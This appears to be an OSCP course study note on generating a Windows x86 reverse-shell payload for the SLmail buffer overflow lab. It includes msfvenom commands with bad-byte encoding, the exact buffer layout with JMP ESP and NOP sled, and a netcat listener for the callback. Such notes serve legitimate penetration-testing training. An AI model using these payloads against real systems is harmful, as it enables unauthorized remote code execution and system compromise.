---
title: "Shellcode Payload — OSCP Study Summary"
clip: pwk-063
tags:
  - oscp/pwk-video
  - oscp/shellcode-payload
---
# Shellcode Payload — OSCP Study Summary

[← Introducing Mona](062%20-%20Introducing%20Mona%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Linux Buffer Overflow →](064%20-%20Linux%20Buffer%20Overflow%20%E2%80%94%20Crossfire%20Lab%20Setup.md)

**Search tags:** #oscp/clip/pwk-063 #oscp/bok/fixing-exploits #oscp/shellcode-payload

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- Generate a Windows x86 reverse TCP payload with `msfvenom` in C format, exclude the SLmail bad bytes, fit it into the controlled buffer, and catch the callback on TCP/443. The tutorial reports 351 encoded bytes and a SYSTEM shell in its specific lab.
- Encode against the measured SLmail bad bytes (`00`, `0A`, `0D`); the lesson’s encoded payload is 351 bytes. Encoders add a decoder stub, so recheck the final bytes and size.
- The 3,500-byte lab buffer calculation is `3500 − 2606 − 4 − 16 − 351 = 523` trailing `C` bytes: `2606 A + 4-byte JMP ESP + 16 NOP + 351-byte payload + 523 C`. Recalculate from actual generated payload length for any other target.
- Start the listener on the same callback port before triggering the lab exploit. The demo obtains a SYSTEM shell because SLmail runs as a service, then the POP3 service crashes when the shell exits.
- The example is an isolated SLmail lab workflow. Current exam guidance permits `msfvenom` with restrictions; validate the current guide and never reuse its address, byte list, or offset.

## Interpretation

- Choose a payload compatible with the target OS/architecture and specify a callback IP reachable from the lab target.
- Regenerate with `-b "\\x00\\x0a\\x0d"`; then inspect bytes and reported size. Encoding changes payload layout and adds a decoder that needs stack space.
- Preserve the EIP offset/address; insert 16 NOPs before the 351-byte shellcode and reduce trailing padding by 16 plus the shellcode size so the buffer remains 3,500 bytes.
- Set up the listener on the callback IP/port before triggering the exploit. Verify the redirect, decoder, and callback in the lab; a generated payload alone proves nothing.
- Record service recovery: the lesson’s SLmail process exits after the reverse shell closes and must be restarted. Do not assume the same privilege or stability on another service.

## Exam workflow

1. Confirm the isolated lab binary is Windows x86, EIP control is verified, and the actual input path’s bad bytes are known.
2. Generate a reverse TCP payload for the lab callback endpoint in C format; regenerate excluding `00`, `0A`, and `0D`. Confirm the final output size is 351 bytes in the lesson’s run.
3. Place 16 `0x90` NOP bytes before the decoder/shellcode. For this lab only, use `2606 A + 4-byte return address + 16 NOP + 351 shellcode + 523 C = 3500`.
4. Start a listener on the exact callback port (443 in the video), set a debugger breakpoint at the lab JMP ESP address, and trigger the exploit only against the isolated SLmail VM.
5. Step through the NOP sled/decoder and confirm the callback. Record that the shell runs as the service account and that SLmail crashes after the session closes; restart before another lab attempt.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these source-backed examples at the matching workflow stage. Replace lab-specific values with authorized inputs; check tool restrictions before exam use.

### Generate the encoded Windows x86 lab payload

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.0.2.100 LPORT=443 -f c -a x86 --platform windows -o shellcode.c
```

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.0.2.100 LPORT=443 -f c -a x86 --platform windows -b "\x00\x0a\x0d" -e x86/shikata_ga_nai -o shellcode.c
```

Replace `192.0.2.100` with the authorized lab callback IP before generation. The byte list is only for this SLmail `PASS` path; the output size may differ with payload options/encoder version, so recalculate the padding instead of assuming 351 bytes.

### Listen for the lab callback

```bash
nc -lvnp 443
```

Start this on the callback host before triggering the lab exploit. Use only in the isolated lab; confirm the callback port is reachable and permitted.


## References

- [Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)
- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← Introducing Mona](062%20-%20Introducing%20Mona%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Linux Buffer Overflow →](064%20-%20Linux%20Buffer%20Overflow%20%E2%80%94%20Crossfire%20Lab%20Setup.md)
